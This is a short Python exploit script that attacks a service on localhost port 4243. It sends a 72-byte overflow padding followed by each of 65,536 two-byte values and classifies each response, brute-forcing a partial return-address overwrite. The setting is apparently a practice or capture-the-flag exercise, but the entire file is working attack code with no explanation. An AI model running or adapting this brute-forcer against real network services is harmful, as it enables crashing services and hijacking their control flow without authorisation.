import socket, sys, struct
def classify(suffix):
    s=socket.socket(); s.settimeout(0.3)
    try: s.connect(("127.0.0.1",4243))
    except: return "noconn"
    try: s.recv(4096)
    except: pass
    try: s.sendall(b"A"*72+suffix)
    except: s.close(); return "senderr"
    out=b""
    try:
        while True:
            d=s.recv(4096)
            if not d: break
            out+=d
    except socket.timeout: out+=b"<T>"
    except: pass
    s.close()
    if b"<T>" in out: return "HANG"
    if b"unauthorized" in out: return "SURVIVE"
    if b"Input received" in out: return "crash"
    return "other:"+repr(out[:50])
hits=[]
for w in range(0x10000):
    c=classify(struct.pack("<H",w))
    if c!="crash" and c!="noconn":
        hits.append((w,c)); print("low16=%04x -> %s"%(w,c)); sys.stdout.flush()
    if w%0x1000==0: print("...at %04x hits %d"%(w,len(hits))); sys.stdout.flush()
print("DONE", [(hex(a),b) for a,b in hits]); sys.stdout.flush()
